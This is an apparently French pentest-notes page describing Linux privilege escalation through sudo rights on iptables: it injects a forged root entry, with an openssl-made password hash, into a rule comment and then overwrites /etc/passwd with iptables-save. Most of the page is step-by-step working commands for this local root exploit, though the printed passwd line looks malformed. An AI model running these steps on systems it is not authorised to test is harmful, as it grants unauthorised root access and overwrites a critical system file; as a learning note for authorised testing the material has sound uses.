---
icon: terminal
---

# Sudo (iptables) - Élévation de privilèges Linux

<figure><img src="../../.gitbook/assets/{17667C7C-F156-4A91-BD54-F52F5758E629}.png" alt="" width="556"><figcaption></figcaption></figure>

#### Étape 1 : Règles de commentaires via iptables <a href="#step-1-commenting-rules-via-iptables" id="step-1-commenting-rules-via-iptables"></a>

Prenons un exemple simple d'une commande `iptables` pour ajouter une règle de pare-feu :

```bash
sudo iptables -A INPUT -i lo -j ACCEPT
```

> Il est possible d'ajouter des commentaires (jusqu'à 256 caractères) à n'importe quelle règle à l'aide de l'option `--comment`.\
> Voici un exemple :

```bash
sudo iptables -A INPUT -i lo -j ACCEPT -m comment --comment $'\nwhoami\n'
```

Cela fonctionne, et on peut le vérifier avec la commande suivante :

<figure><img src="../../.gitbook/assets/{D95DC442-7A25-4FBA-9454-BC6ED9264E14}.png" alt=""><figcaption></figcaption></figure>

#### Observation d'une potentielle vulnérabilité

Avec l'option `-f` de la commande `iptables-save`, il est possible de créer des fichiers en tant que root contenant le contenu des règles `iptables`. Par exemple :

```bash
sudo /usr/sbin/iptables-save -f test
```

<figure><img src="../../.gitbook/assets/image (756).png" alt=""><figcaption></figcaption></figure>

Les étapes pour exploiter cette vulnérabilité et obtenir une escalade des privilèges sont les suivantes :

1. **Générer un mot de passe root chiffré**\
   Utilisez `openssl` pour chiffrer le nouveau mot de passe au format approprié :

```bash
openssl passwd jordan1234
```

$1$l.gPAsBk$R9avz6cb3xAGhuCvecolm0

2. **Injecter la commande de modification du mot de passe**\
   À l'aide de l'option `--comment`, injectez la commande suivante pour modifier le mot de passe root

{% code overflow="wrap" %}
```bash
sudo /usr/sbin/iptables -A INPUT -i lo -j ACCEPT -m comment --comment $'\nroot:$1$l.gPAsBk$R9avz6cb3xAGhuCvecolm0:root:/root:/bin/bash\n'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (757).png" alt=""><figcaption></figcaption></figure>

3. Écraser `/etc/passwd`en exécutant

```bash
sudo /usr/sbin/iptables-save -f /etc/passwd
```
